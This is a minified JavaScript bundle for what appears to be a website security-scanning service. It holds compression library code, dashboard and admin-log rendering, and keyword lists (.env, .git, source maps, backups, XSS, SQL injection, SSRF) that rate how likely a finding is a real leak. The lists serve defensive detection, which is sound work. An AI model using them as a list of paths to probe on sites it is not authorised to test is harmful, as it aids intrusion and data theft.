1;for(;;){for(j=E-U,H=y[$]<O?(P=0,y[$]):y[$]>O?(P=ve[se+y[$]],L[te+y[$]]):(P=96,0),k=1<<E-U,d=x=1<<N;m[R+(A>>U)+(x-=k)]=j<<24|P<<16|H|0,x!==0;);for(k=1<<E-1;A&k;)k>>=1;if(k!==0?(A&=k-1,A+=k):A=0,$++,--Y[E]==0){if(E===B)break;E=c[p+y[$]]}if(J<E&&(A&C)!==z){for(U===0&&(U=J),R+=d,q=1<<(N=E-U);N+U<B&&!((q-=Y[N+U])<=0);)N++,q<<=1;if(ie+=1<<N,h===1&&852<ie||h===2&&592<ie)return 1;m[z=A&C]=J<<24|N<<16|R-f|0}}return A!==0&&(m[R+A]=E-U<<24|64<<16|0),b.bits=J,0}},{"../utils/common":41}],51:[function(i,r,s){r.exports={2:"need dictionary",1:"stream end",0:"","-1":"file error","-2":"stream error","-3":"data error","-4":"insufficient memory","-5":"buffer error","-6":"incompatible version"}},{}],52:[function(i,r,s){var a=i("../utils/common"),o=0,n=1;function l(_){for(var T=_.length;0<=--T;)_[T]=0}var u=0,h=29,c=256,p=c+1+h,v=30,m=19,f=2*p+1,y=15,b=16,k=7,x=256,z=16,C=17,R=18,O=[0,0,0,0,0,0,0,0,1,1,1,1,2,2,2,2,3,3,3,3,4,4,4,4,5,5,5,5,0],j=[0,0,0,0,1,1,2,2,3,3,4,4,5,5,6,6,7,7,8,8,9,9,10,10,11,11,12,12,13,13],P=[0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,2,3,7],H=[16,17,18,0,8,7,9,6,10,5,11,4,12,3,13,2,14,1,15],K=new Array(2*(p+2));l(K);var E=new Array(2*v);l(E);var $=new Array(512);l($);var d=new Array(256);l(d);var B=new Array(h);l(B);var J,N,U,q=new Array(v);function ie(_,T,W,Z,M){this.static_tree=_,this.extra_bits=T,this.extra_base=W,this.elems=Z,this.max_length=M,this.has_stree=_&&_.length}function A(_,T){this.dyn_tree=_,this.max_code=0,this.stat_desc=T}function L(_){return _<256?$[_]:$[256+(_>>>7)]}function te(_,T){_.pending_buf[_.pending++]=255&T,_.pending_buf[_.pending++]=T>>>8&255}function Y(_,T,W){_.bi_valid>b-W?(_.bi_buf|=T<<_.bi_valid&65535,te(_,_.bi_buf),_.bi_buf=T>>b-_.bi_valid,_.bi_valid+=W-b):(_.bi_buf|=T<<_.bi_valid&65535,_.bi_valid+=W)}function X(_,T,W){Y(_,W[2*T],W[2*T+1])}function ve(_,T){for(var W=0;W|=1&_,_>>>=1,W<<=1,0<--T;);return W>>>1}function se(_,T,W){var Z,M,V=new Array(y+1),ee=0;for(Z=1;Z<=y;Z++)V[Z]=ee=ee+W[Z-1]<<1;for(M=0;M<=T;M++){var G=_[2*M+1];G!==0&&(_[2*M]=ve(V[G]++,G))}}function le(_){var T;for(T=0;T<p;T++)_.dyn_ltree[2*T]=0;for(T=0;T<v;T++)_.dyn_dtree[2*T]=0;for(T=0;T<m;T++)_.bl_tree[2*T]=0;_.dyn_ltree[2*x]=1,_.opt_len=_.static_len=0,_.last_lit=_.matches=0}function oe(_){8<_.bi_valid?te(_,_.bi_buf):0<_.bi_valid&&(_.pending_buf[_.pending++]=_.bi_buf),_.bi_buf=0,_.bi_valid=0}function re(_,T,W,Z){var M=2*T,V=2*W;return _[M]<_[V]||_[M]===_[V]&&Z[T]<=Z[W]}function de(_,T,W){for(var Z=_.heap[W],M=W<<1;M<=_.heap_len&&(M<_.heap_len&&re(T,_.heap[M+1],_.heap[M],_.depth)&&M++,!re(T,Z,_.heap[M],_.depth));)_.heap[W]=_.heap[M],W=M,M<<=1;_.heap[W]=Z}function Ee(_,T,W){var Z,M,V,ee,G=0;if(_.last_lit!==0)for(;Z=_.pending_buf[_.d_buf+2*G]<<8|_.pending_buf[_.d_buf+2*G+1],M=_.pending_buf[_.l_buf+G],G++,Z===0?X(_,M,T):(X(_,(V=d[M])+c+1,T),(ee=O[V])!==0&&Y(_,M-=B[V],ee),X(_,V=L(--Z),W),(ee=j[V])!==0&&Y(_,Z-=q[V],ee)),G<_.last_lit;);X(_,x,T)}function Ae(_,T){var W,Z,M,V=T.dyn_tree,ee=T.stat_desc.static_tree,G=T.stat_desc.has_stree,ae=T.stat_desc.elems,he=-1;for(_.heap_len=0,_.heap_max=f,W=0;W<ae;W++)V[2*W]!==0?(_.heap[++_.heap_len]=he=W,_.depth[W]=0):V[2*W+1]=0;for(;_.heap_len<2;)V[2*(M=_.heap[++_.heap_len]=he<2?++he:0)]=1,_.depth[M]=0,_.opt_len--,G&&(_.static_len-=ee[2*M+1]);for(T.max_code=he,W=_.heap_len>>1;1<=W;W--)de(_,V,W);for(M=ae;W=_.heap[1],_.heap[1]=_.heap[_.heap_len--],de(_,V,1),Z=_.heap[1],_.heap[--_.heap_max]=W,_.heap[--_.heap_max]=Z,V[2*M]=V[2*W]+V[2*Z],_.depth[M]=(_.depth[W]>=_.depth[Z]?_.depth[W]:_.depth[Z])+1,V[2*W+1]=V[2*Z+1]=M,_.heap[1]=M++,de(_,V,1),2<=_.heap_len;);_.heap[--_.heap_max]=_.heap[1],(function(ue,Me){var Ct,Ue,zt,xe,Ut,wi,qe=Me.dyn_tree,on=Me.max_code,Hr=Me.stat_desc.static_tree,$r=Me.stat_desc.has_stree,Nr=Me.stat_desc.extra_bits,ln=Me.stat_desc.extra_base,Tt=Me.stat_desc.max_length,qt=0;for(xe=0;xe<=y;xe++)ue.bl_count[xe]=0;for(qe[2*ue.heap[ue.heap_max]+1]=0,Ct=ue.heap_max+1;Ct<f;Ct++)Tt<(xe=qe[2*qe[2*(Ue=ue.heap[Ct])+1]+1]+1)&&(xe=Tt,qt++),qe[2*Ue+1]=xe,on<Ue||(ue.bl_count[xe]++,Ut=0,ln<=Ue&&(Ut=Nr[Ue-ln]),wi=qe[2*Ue],ue.opt_len+=wi*(xe+Ut),$r&&(ue.static_len+=wi*(Hr[2*Ue+1]+Ut)));if(qt!==0){do{for(xe=Tt-1;ue.bl_count[xe]===0;)xe--;ue.bl_count[xe]--,ue.bl_count[xe+1]+=2,ue.bl_count[Tt]--,qt-=2}while(0<qt);for(xe=Tt;xe!==0;xe--)for(Ue=ue.bl_count[xe];Ue!==0;)on<(zt=ue.heap[--Ct])||(qe[2*zt+1]!==xe&&(ue.opt_len+=(xe-qe[2*zt+1])*qe[2*zt],qe[2*zt+1]=xe),Ue--)}})(_,T),se(V,he,_.bl_count)}function g(_,T,W){var Z,M,V=-1,ee=T[1],G=0,ae=7,he=4;for(ee===0&&(ae=138,he=3),T[2*(W+1)+1]=65535,Z=0;Z<=W;Z++)M=ee,ee=T[2*(Z+1)+1],++G<ae&&M===ee||(G<he?_.bl_tree[2*M]+=G:M!==0?(M!==V&&_.bl_tree[2*M]++,_.bl_tree[2*z]++):G<=10?_.bl_tree[2*C]++:_.bl_tree[2*R]++,V=M,he=(G=0)===ee?(ae=138,3):M===ee?(ae=6,3):(ae=7,4))}function D(_,T,W){var Z,M,V=-1,ee=T[1],G=0,ae=7,he=4;for(ee===0&&(ae=138,he=3),Z=0;Z<=W;Z++)if(M=ee,ee=T[2*(Z+1)+1],!(++G<ae&&M===ee)){if(G<he)for(;X(_,M,_.bl_tree),--G!=0;);else M!==0?(M!==V&&(X(_,M,_.bl_tree),G--),X(_,z,_.bl_tree),Y(_,G-3,2)):G<=10?(X(_,C,_.bl_tree),Y(_,G-3,3)):(X(_,R,_.bl_tree),Y(_,G-11,7));V=M,he=(G=0)===ee?(ae=138,3):M===ee?(ae=6,3):(ae=7,4)}}l(q);var F=!1;function S(_,T,W,Z){Y(_,(u<<1)+(Z?1:0),3),(function(M,V,ee,G){oe(M),te(M,ee),te(M,~ee),a.arraySet(M.pending_buf,M.window,V,ee,M.pending),M.pending+=ee})(_,T,W)}s._tr_init=function(_){F||((function(){var T,W,Z,M,V,ee=new Array(y+1);for(M=Z=0;M<h-1;M++)for(B[M]=Z,T=0;T<1<<O[M];T++)d[Z++]=M;for(d[Z-1]=M,M=V=0;M<16;M++)for(q[M]=V,T=0;T<1<<j[M];T++)$[V++]=M;for(V>>=7;M<v;M++)for(q[M]=V<<7,T=0;T<1<<j[M]-7;T++)$[256+V++]=M;for(W=0;W<=y;W++)ee[W]=0;for(T=0;T<=143;)K[2*T+1]=8,T++,ee[8]++;for(;T<=255;)K[2*T+1]=9,T++,ee[9]++;for(;T<=279;)K[2*T+1]=7,T++,ee[7]++;for(;T<=287;)K[2*T+1]=8,T++,ee[8]++;for(se(K,p+1,ee),T=0;T<v;T++)E[2*T+1]=5,E[2*T]=ve(T,5);J=new ie(K,O,c+1,p,y),N=new ie(E,j,0,v,y),U=new ie(new Array(0),P,0,m,k)})(),F=!0),_.l_desc=new A(_.dyn_ltree,J),_.d_desc=new A(_.dyn_dtree,N),_.bl_desc=new A(_.bl_tree,U),_.bi_buf=0,_.bi_valid=0,le(_)},s._tr_stored_block=S,s._tr_flush_block=function(_,T,W,Z){var M,V,ee=0;0<_.level?(_.strm.data_type===2&&(_.strm.data_type=(function(G){var ae,he=4093624447;for(ae=0;ae<=31;ae++,he>>>=1)if(1&he&&G.dyn_ltree[2*ae]!==0)return o;if(G.dyn_ltree[18]!==0||G.dyn_ltree[20]!==0||G.dyn_ltree[26]!==0)return n;for(ae=32;ae<c;ae++)if(G.dyn_ltree[2*ae]!==0)return n;return o})(_)),Ae(_,_.l_desc),Ae(_,_.d_desc),ee=(function(G){var ae;for(g(G,G.dyn_ltree,G.l_desc.max_code),g(G,G.dyn_dtree,G.d_desc.max_code),Ae(G,G.bl_desc),ae=m-1;3<=ae&&G.bl_tree[2*H[ae]+1]===0;ae--);return G.opt_len+=3*(ae+1)+5+5+4,ae})(_),M=_.opt_len+3+7>>>3,(V=_.static_len+3+7>>>3)<=M&&(M=V)):M=V=W+5,W+4<=M&&T!==-1?S(_,T,W,Z):_.strategy===4||V===M?(Y(_,2+(Z?1:0),3),Ee(_,K,E)):(Y(_,4+(Z?1:0),3),(function(G,ae,he,ue){var Me;for(Y(G,ae-257,5),Y(G,he-1,5),Y(G,ue-4,4),Me=0;Me<ue;Me++)Y(G,G.bl_tree[2*H[Me]+1],3);D(G,G.dyn_ltree,ae-1),D(G,G.dyn_dtree,he-1)})(_,_.l_desc.max_code+1,_.d_desc.max_code+1,ee+1),Ee(_,_.dyn_ltree,_.dyn_dtree)),le(_),Z&&oe(_)},s._tr_tally=function(_,T,W){return _.pending_buf[_.d_buf+2*_.last_lit]=T>>>8&255,_.pending_buf[_.d_buf+2*_.last_lit+1]=255&T,_.pending_buf[_.l_buf+_.last_lit]=255&W,_.last_lit++,T===0?_.dyn_ltree[2*W]++:(_.matches++,T--,_.dyn_ltree[2*(d[W]+c+1)]++,_.dyn_dtree[2*L(T)]++),_.last_lit===_.lit_bufsize-1},s._tr_align=function(_){Y(_,2,3),X(_,x,K),(function(T){T.bi_valid===16?(te(T,T.bi_buf),T.bi_buf=0,T.bi_valid=0):8<=T.bi_valid&&(T.pending_buf[T.pending++]=255&T.bi_buf,T.bi_buf>>=8,T.bi_valid-=8)})(_)}},{"../utils/common":41}],53:[function(i,r,s){r.exports=function(){this.input=null,this.next_in=0,this.avail_in=0,this.total_in=0,this.output=null,this.next_out=0,this.avail_out=0,this.total_out=0,this.msg="",this.state=null,this.data_type=2,this.adler=0}},{}],54:[function(i,r,s){(function(a){(function(o,n){if(!o.setImmediate){var l,u,h,c,p=1,v={},m=!1,f=o.document,y=Object.getPrototypeOf&&Object.getPrototypeOf(o);y=y&&y.setTimeout?y:o,l={}.toString.call(o.process)==="[object process]"?function(z){process.nextTick(function(){k(z)})}:(function(){if(o.postMessage&&!o.importScripts){var z=!0,C=o.onmessage;return o.onmessage=function(){z=!1},o.postMessage("","*"),o.onmessage=C,z}})()?(c="setImmediate$"+Math.random()+"$",o.addEventListener?o.addEventListener("message",x,!1):o.attachEvent("onmessage",x),function(z){o.postMessage(c+z,"*")}):o.MessageChannel?((h=new MessageChannel).port1.onmessage=function(z){k(z.data)},function(z){h.port2.postMessage(z)}):f&&"onreadystatechange"in f.createElement("script")?(u=f.documentElement,function(z){var C=f.createElement("script");C.onreadystatechange=function(){k(z),C.onreadystatechange=null,u.removeChild(C),C=null},u.appendChild(C)}):function(z){setTimeout(k,0,z)},y.setImmediate=function(z){typeof z!="function"&&(z=new Function(""+z));for(var C=new Array(arguments.length-1),R=0;R<C.length;R++)C[R]=arguments[R+1];var O={callback:z,args:C};return v[p]=O,l(p),p++},y.clearImmediate=b}function b(z){delete v[z]}function k(z){if(m)setTimeout(k,0,z);else{var C=v[z];if(C){m=!0;try{(function(R){var O=R.callback,j=R.args;switch(j.length){case 0:O();break;case 1:O(j[0]);break;case 2:O(j[0],j[1]);break;case 3:O(j[0],j[1],j[2]);break;default:O.apply(n,j)}})(C)}finally{b(z),m=!1}}}}function x(z){z.source===o&&typeof z.data=="string"&&z.data.indexOf(c)===0&&k(+z.data.slice(c.length))}})(typeof self>"u"?a===void 0?this:a:self)}).call(this,typeof Zt<"u"?Zt:typeof self<"u"?self:typeof window<"u"?window:{})},{}]},{},[10])(10)})})(ki)),ki.exports}var Us=Ds();const qs=Ns(Us);function Ws(e){let t=document.getElementById("auth-guest"),i=document.getElementById("auth-register"),r=document.getElementById("auth-reset"),s=document.getElementById("auth-logged");t&&(t.style.display="block"),i&&(i.style.display="none"),r&&(r.style.display="none"),s&&(s.style.display="none")}function Ai(e){if(e==null)return"--";let t=parseInt(e,10);return isNaN(t)?String(e):t.toLocaleString("zh-CN")}function Ne(){return me()?Jr().then(function(e){let t=e&&e.success&&e.data&&typeof e.data.credits=="number"?e.data.credits:e&&typeof e.credits=="number"?e.credits:null;bt("user-credits","额度："+Ai(t));let i=document.getElementById("credits-balance");return i&&(i.textContent=Ai(t)),t}).catch(function(){bt("user-credits","额度：--")}):(bt("user-credits","额度：--"),Promise.resolve(null))}function Zi(e){e=parseInt(e,10)||1;let t=10,i=(e-1)*t,r=document.getElementById("credits-usage-list");r&&(r.innerHTML='<div style="text-align:center;padding:20px;color:var(--text-secondary)">正在读取使用记录...</div>'),Ne(),Kr(t,i).then(function(s){let a=s&&s.data&&s.data.logs||s&&s.logs||[],o=s&&s.data&&s.data.total||s&&s.total||a.length,n=s&&s.meta||{},l=n.limit||t,u=n.offset||i,h=Math.floor(u/l)+1,c=Math.max(1,Math.ceil(o/l));Zs(a),qi("credits-pagination",h,c,function(p){Zi(p)}),Xe("credits-pagination",c>1?"flex":"none")}).catch(function(s){r&&(r.innerHTML='<div style="text-align:center;padding:20px;color:var(--danger)">读取使用记录失败</div>')})}function Zs(e){let t=document.getElementById("credits-usage-list");if(!t)return;if(!e||e.length===0){t.innerHTML='<div style="text-align:center;padding:24px;color:var(--text-secondary)">近 30 天内没有额度变动记录</div>';return}let i='<div style="display:flex;flex-direction:column;gap:8px">';e.forEach(function(r){let s=r.amount||0,a=s<0?"var(--danger)":"var(--success)",o=(s>0?"+":"")+s;i+='<div style="display:flex;align-items:center;justify-content:space-between;padding:10px;background:var(--bg);border:1px solid var(--border);border-radius:2px">',i+="<div>",i+='<div style="font-size:13px;font-weight:600">'+w(r.action||"额度变动")+"</div>",i+='<div style="font-size:11px;color:var(--text-secondary);margin-top:2px">'+fi(r.created_at)+"</div>",i+="</div>",i+='<div style="text-align:right">',i+='<div style="font-size:13px;font-weight:700;color:'+a+'">'+o+"</div>",i+='<div style="font-size:11px;color:var(--text-secondary);margin-top:2px">余额 '+Ai(r.balance_after)+"</div>",i+="</div></div>"}),i+="</div>",t.innerHTML=i}function Xs(){let e=document.getElementById("scan-task-list");e&&Qr().then(function(t){let i=t&&t.tasks||[];if(!i.length){e.innerHTML='<div class="card-desc">暂无扫描任务</div>';return}e.innerHTML=i.map(function(r){let s=r.status||"pending",a=s==="paused"?'<button class="btn btn-secondary" data-task-action="resume" data-task-id="'+w(r.task_id)+'">恢复</button>':s==="pending"?'<button class="btn btn-secondary" data-task-action="pause" data-task-id="'+w(r.task_id)+'">暂停</button>':"";return["pending","paused","running"].includes(s)&&(a+=' <button class="btn btn-danger" data-task-action="cancel" data-task-id="'+w(r.task_id)+'">取消</button>'),["failed","timeout"].includes(s)&&(a+=' <button class="btn btn-secondary" data-task-action="retry" data-task-id="'+w(r.task_id)+'">重试</button>'),'<div style="display:flex;justify-content:space-between;gap:10px;align-items:center;padding:10px;border-bottom:1px solid var(--border)"><div><strong>'+w(r.url||"-")+'</strong><div class="card-desc">'+w(s)+" · "+w(r.task_id||"")+"</div></div><div>"+a+"</div></div>"}).join("")}).catch(function(t){e.innerHTML='<div class="auth-form-error">'+w(t.message||"任务读取失败")+"</div>"})}document.addEventListener("click",function(e){let t=e.target&&e.target.closest("[data-task-action]");if(!t)return;let i=t.dataset.taskAction;(i==="pause"?es:i==="resume"?ts:i==="retry"?ns:is)(t.dataset.taskId).then(Xs).catch(function(s){I(s.message||"任务操作失败")})});function ot(){let e=document.getElementById("admin-audit-logs"),t=document.getElementById("admin-email-logs"),i=document.getElementById("admin-audit-summary");e&&(e.innerHTML='<div class="loading">正在读取操作日志...</div>'),t&&(t.innerHTML='<div class="loading">正在读取邮件日志...</div>');let r={username:(document.getElementById("admin-log-username")||{}).value||"",resource_id:(document.getElementById("admin-log-target")||{}).value||"",action:(document.getElementById("admin-log-action")||{}).value||"",resource_type:(document.getElementById("admin-log-resource-type")||{}).value||"",status:(document.getElementById("admin-log-status")||{}).value||""},s=Number((document.getElementById("admin-log-days")||{}).value||30),a=(document.getElementById("admin-user-query")||{}).value||"",o=(document.getElementById("admin-user-role")||{}).value||"",n=(document.getElementById("admin-user-active")||{}).value||"";Promise.all([ls(50,0,"",r),us(),ds(),cs(s),fs(a,o,n)]).then(function(l){let u=l[0]&&l[0].data&&l[0].data.logs||[],h=l[1]&&l[1].data&&l[1].data.logs||[],c=l[2]&&l[2].data||{},p=l[3]&&l[3].data||{},v=l[4]&&l[4].data&&l[4].data.users||[];i&&(i.innerHTML=Gs(c));let m=document.getElementById("admin-dashboard-stats");m&&(m.innerHTML=Js(p)),e&&(e.innerHTML=vn(u,"action")),t&&(t.innerHTML=vn(h,"email_type"));let f=document.getElementById("admin-user-list");f&&(f.innerHTML=Vs(v))}).catch(function(l){let u=w(l.message||"日志读取失败");e&&(e.innerHTML='<div class="auth-form-error">'+u+"</div>"),t&&(t.innerHTML='<div class="auth-form-error">'+u+"</div>")})}function Vs(e){return e.length?'<div style="display:grid;gap:8px">'+e.map(function(t){let i=["admin","user"].map(function(r){return'<option value="'+r+'"'+(t.system_role===r?" selected":"")+">"+(r==="admin"?"系统管理员":"普通用户")+"</option>"}).join("");return'<div style="display:grid;grid-template-columns:minmax(120px,1fr) minmax(150px,1fr) 110px 90px;gap:8px;align-items:center;padding:10px;background:var(--bg);border:1px solid var(--border);border-radius:2px;font-size:12px"><div><strong>'+w(t.username||"-")+'</strong><div class="card-desc">#'+w(String(t.id))+" · "+w(t.created_at||"")+"</div></div><div>"+w(t.email||t.phone||"未填写联系方式")+'<div class="card-desc">积分 '+w(String(t.credits||0))+'</div></div><select data-admin-system-role="'+w(String(t.id))+'">'+i+'</select><button class="btn '+(t.is_active?"btn-danger":"btn-secondary")+'" data-admin-user-active="'+w(String(t.id))+'" data-next-active="'+(t.is_active?"0":"1")+'">'+(t.is_active?"停用":"启用")+"</button></div>"}).join("")+"</div>":'<div class="card-desc">没有匹配的用户</div>'}function Gs(e){let t=e.by_action||[],i=t.slice(0,8).map(function(r){let s=Math.max(4,Math.round(r.count/Math.max(1,t[0]&&t[0].count||1)*100));return'<div style="display:grid;grid-template-columns:130px 1fr 42px;gap:8px;align-items:center;font-size:12px;margin-top:7px"><span>'+w(r.action||"-")+'</span><span style="height:7px;background:var(--border);border-radius:4px;overflow:hidden"><i style="display:block;width:'+s+'%;height:100%;background:var(--primary)"></i></span><strong>'+w(String(r.count||0))+"</strong></div>"}).join("");return'<div style="padding:12px;background:var(--bg);border:1px solid var(--border);border-radius:2px"><strong>操作统计</strong><div style="font-size:22px;margin-top:5px">'+w(String(e.total||0))+'<small style="font-size:12px;color:var(--text-secondary);margin-left:6px">条审计记录</small></div>'+(i||'<div class="card-desc">暂无统计数据</div>')+"</div>"}function Js(e){let t=e.scans||{},i=e.findings||{},r=e.tasks||{},s=(t.by_day||[]).slice(-14),a=Math.max(1,...s.map(function(c){return Number(c.count||0)})),o=s.map(function(c){let p=Math.max(5,Math.round(Number(c.count||0)/a*72));return'<div title="'+w((c.date||"")+": "+(c.count||0))+'" style="flex:1;min-width:12px;height:78px;display:flex;align-items:flex-end;justify-content:center"><i style="display:block;width:70%;height:'+p+'px;background:var(--primary);border-radius:2px 2px 0 0"></i></div>'}).join(""),n=(i.by_severity||[]).slice(0,6).map(function(c){return'<span style="padding:4px 7px;border:1px solid var(--border);border-radius:10px;font-size:11px">'+w(c.severity||"-")+" "+w(String(c.count||0))+"</span>"}).join(""),l=(t.by_risk||[]).slice(0,5).map(function(c){return'<span style="padding:4px 7px;border:1px solid var(--border);border-radius:10px;font-size:11px">风险 '+w(c.risk||"-")+" "+w(String(c.count||0))+"</span>"}).join(""),u=(r.by_status||[]).slice(0,6).map(function(c){return'<span style="padding:4px 7px;border:1px solid var(--border);border-radius:10px;font-size:11px">'+w(c.status||"-")+" "+w(String(c.count||0))+"</span>"}).join(""),h=(i.by_type||[]).slice(0,5).map(function(c){return'<span style="padding:4px 7px;border:1px solid var(--border);border-radius:10px;font-size:11px">'+w(c.type||"-")+" "+w(String(c.count||0))+"</span>"}).join("");return'<div style="display:grid;grid-template-columns:repeat(3,minmax(0,1fr));gap:8px"><div style="padding:10px;background:var(--bg);border:1px solid var(--border);border-radius:2px"><small>周期扫描</small><strong style="display:block;font-size:20px;margin-top:4px">'+w(String(t.total||0))+'</strong></div><div style="padding:10px;background:var(--bg);border:1px solid var(--border);border-radius:2px"><small>发现项</small><strong style="display:block;font-size:20px;margin-top:4px">'+w(String(i.total||0))+'</strong></div><div style="padding:10px;background:var(--bg);border:1px solid var(--border);border-radius:2px"><small>失败/超时任务</small><strong style="display:block;font-size:20px;margin-top:4px">'+w(String(r.failed||0))+'</strong></div></div><div style="margin-top:10px;padding:10px;background:var(--bg);border:1px solid var(--border);border-radius:2px"><div style="font-size:12px;font-weight:600">近 '+w(String(e.period_days||30))+' 天扫描趋势</div><div style="display:flex;gap:4px;align-items:flex-end;height:82px;margin-top:6px">'+(o||'<span class="card-desc">暂无扫描数据</span>')+'</div></div><div style="display:flex;gap:6px;flex-wrap:wrap;margin-top:8px">'+(n||'<span class="card-desc">暂无风险数据</span>')+(l?'<span style="width:1px;background:var(--border)"></span>'+l:"")+(h?'<span style="width:1px;background:var(--border)"></span>'+h:"")+(u?'<span style="width:1px;background:var(--border)"></span>'+u:"")+"</div>"}function Ks(){let e={status:(document.getElementById("admin-log-status")||{}).value||"",action:(document.getElementById("admin-log-action")||{}).value||"",resource_type:(document.getElementById("admin-log-resource-type")||{}).value||"",limit:5e3};ps(e).then(function(t){let i=new Blob([t.content],{type:"text/csv;charset=utf-8"}),r=document.createElement("a");r.href=URL.createObjectURL(i),r.download=t.filename||"audit-logs.csv",document.body.appendChild(r),r.click(),r.remove(),setTimeout(function(){URL.revokeObjectURL(r.href)},0),I("日志导出已开始")}).catch(function(t){I(t.message||"日志导出失败","error")})}document.addEventListener("click",function(e){e.target&&e.target.id==="admin-log-filter"&&ot(),e.target&&e.target.id==="admin-log-export"&&Ks(),e.target&&e.target.id==="admin-user-filter"&&ot();let t=e.target&&e.target.closest("[data-admin-user-active]");t&&confirm("确认修改该账号状态吗？")&&Fn(t.dataset.adminUserActive,{is_active:t.dataset.nextActive==="1"}).then(function(i){if(!i.success)throw new Error(i.message||"操作失败");I("账号状态已更新"),ot()}).catch(function(i){I(i.message||"操作失败","error")})});document.addEventListener("change",function(e){if(e.target&&e.target.matches("[data-admin-system-role]")){let t=e.target;if(!confirm("确认将该用户角色调整为 "+t.value+" 吗？")){ot();return}Fn(t.dataset.adminSystemRole,{system_role:t.value}).then(function(i){if(!i.success)throw new Error(i.message||"操作失败");I("用户角色已更新"),ot()}).catch(function(i){I(i.message||"操作失败","error"),ot()})}});document.addEventListener("change",function(e){e.target&&e.target.id==="admin-log-days"&&ot()});function vn(e,t){return e.length?'<div style="display:grid;gap:8px">'+e.map(function(i){let r=i[t]||"-",s=i.resource_type?i.resource_type+":"+(i.resource_id||"-"):i.recipient_masked||"",a=i.status?" · "+i.status:"";return'<div style="padding:10px;background:var(--bg);border:1px solid var(--border);border-radius:2px;font-size:12px"><strong>'+w(r)+"</strong>"+w(a)+'<div style="color:var(--text-secondary);margin-top:4px">'+w(i.username||"用户#"+(i.user_id||"匿名"))+" · "+w(s)+" · "+w(i.client_ip||"-")+" · "+w(i.created_at||"")+"</div>"+(i.error_message?'<div style="color:var(--danger);margin-top:4px">'+w(i.error_message)+"</div>":"")+"</div>"}).join("")+"</div>":'<div class="card-desc">暂无记录</div>'}typeof window<"u"&&(window.doResetPassword=function(){let e=document.getElementById("reset-password-token"),t=document.getElementById("reset-new-password"),i=document.getElementById("reset-new-password2"),r=e?e.value.trim():"",s=t?t.value.trim():"",a=i?i.value.trim():"";if(!r){I("请输入重置 令牌");return}if(!s||s.length<6){I("新密码至少 6 个字符");return}if(s!==a){I("两次密码不一致");return}Se("/api/auth/password-reset/confirm",{token:r,new_password:s}).then(function(o){o&&o.success?(I("密码重置成功，请重新登录"),Ws()):I(Je(o)||"密码重置失败")}).catch(function(o){I("密码重置失败："+o.message)})},window.doResendVerification=function(){resendVerification().then(function(e){I(e&&e.message||"验证邮件已重新发送")}).catch(function(e){I("重新发送失败："+e.message)})},window.doVerifyEmailFromToken=function(){let e=document.getElementById("verify-email-token"),t=e?e.value.trim():"";if(!t){I("请输入邮箱验证 令牌");return}Se("/api/auth/verify-email",{token:t}).then(function(i){i&&i.success?I("邮箱验证成功"):I(Je(i)||"邮箱验证失败")}).catch(function(i){I("邮箱验证失败："+i.message)})});typeof window<"u"&&(window.refreshAuthChallenge=window.refreshAuthChallenge||function(){});const Zn=["源码","source map",".map","目录索引","目录遍历","路径遍历","敏感文件","泄露","注释","debug","backup","备份","phpinfo",".git",".env","source","map","index of","listing","xss","sql 注入","sqli","ssrf","open redirect","重定向","登录态","权限","csrf","idor","traversal","弱口令","防爆破","cookie","waf"],Ys=new Set(["path","url","snippet","body_hint","method","detected","header","value","reason","impact","limitation"]);function Ie(e){return String(e||"").toLowerCase()}function Xn(e){return[e&&e.name,e&&e.title,e&&e.summary,e&&e.description,e&&e.type,e&&e.category,e&&e.evidence_text,e&&e.evidence_html,e&&e.evidence&&JSON.stringify(e.evidence)].filter(Boolean).join(" ")}function Vn(e){if(!e||typeof e!="object")return!1;const t=e.evidence&&typeof e.evidence=="object"?e.evidence:null;return t?Object.keys(t).some(i=>Ys.has(i)&&t[i]!==void 0&&t[i]!==null&&String(t[i]).trim()!==""):!1}function Gn(e){if(!e||typeof e!="object")return!1;const t=e.evidence&&typeof e.evidence=="object"?e.evidence:null;if(!t)return!1;const i=Object.values(t).filter(Boolean).map(r=>String(r).toLowerCase()).join(" ");return i?["sourcemappingurl","source map",".map",".env",".git",".svn",".bak","backup","dump","phpinfo","index of","directory listing","目录索引","敏感文件","源码泄露","注释","debug"].some(r=>i.includes(r)):!1}function Qs(e){if(!e||typeof e!="object")return"low";const t=Ie(Xn(e)),i=e.evidence&&typeof e.evidence=="object"?e.evidence:null,r=Ie(e.severity),s=Gn(e),a=Vn(e),o=Zn.some(n=>t.includes(n));return s?"high":a&&o||(r==="high"||r==="critical")&&o?"medium":i&&(Ie(i.path).includes(".env")||Ie(i.path).includes(".git")||Ie(i.path).includes(".map")||Ie(i.url).includes(".env")||Ie(i.url).includes(".git")||Ie(i.url).includes(".map"))?"high":(o&&(t.includes("source")||t.includes("泄露")||t.includes("敏感")),"low")}function ea(e){if(!e||typeof e!="object")return!1;const t=Ie(Xn(e)),i=e.evidence&&typeof e.evidence=="object"?e.evidence:null,r=Ie(e.type)||Ie(e.category),s=Zn.some(n=>t.includes(n)),a=Vn(e);return!!(Gn(e)||a&&s||(r==="exposed"||r==="exposure"||r==="sensitive"||r==="leak")&&(s||i)||(Ie(e.name).includes("源码")||Ie(e.name).includes("敏感文件")||Ie(e.name).includes("源码泄露"))&&a)}function ta(e){return(Array.isArray(e)?e:[]).filter(ea).map(t=>({...t,confidence:Qs(t)})).sort((t,i)=>{const r={high:3,medium:2,low:1},s=(r[i.confidence]||0)-(r[t.confidence]||0);if(s!==0)return s;const a={critical:4,high:3,medium:2,low:1,info:0};return(a[i.severity]||0)-(a[t.severity]||0)})}function ia(e){const t={high:0,medium:0,low:0};return(Array.isArray(e)?e:[]).forEach(i=>{const r=String(i&&i.confidence||"low").toLowerCase();t[r]!==void 0&&(t[r]+=1)}),t}function hn(){return["源码映射文件","目录索引与备份文件","HTML 注释与调试信息","敏感配置与暴露路径","登录态与权限控制","重定向与路径校验","弱口令与防爆破","XSS / SQL 注入 / SSRF 线索","基础安全响应头"]}function Be(...e){return window.navigateTo(...e)}let ce=null,Ke=null,Jn="nginx",ke=!1,hi=1,_i=5,Ot="",di="",Pe=!1,ht=null,We=null,De=null,Fe=[],Re=0,Vt=0,mn=["正在初始化扫描引擎...","DNS 域名解析中...","建立 TCP 连接...","发送 HTTP 请求...","检查响应头安全配置...","检查 HSTS 配置...","检查 CSP 内容安全策略...","检查 X-Frame-Options...","检查 X-Content-Type-Options...","检查 Referrer-Policy...","检查 Permissions-Policy...","检测 SSL/TLS 证书...","验证证书链完整性...","检查证书有效期...","扫描敏感路径...","识别登录态与重定向风险...","检查 XSS 反射与存储特征...","检查 SQL 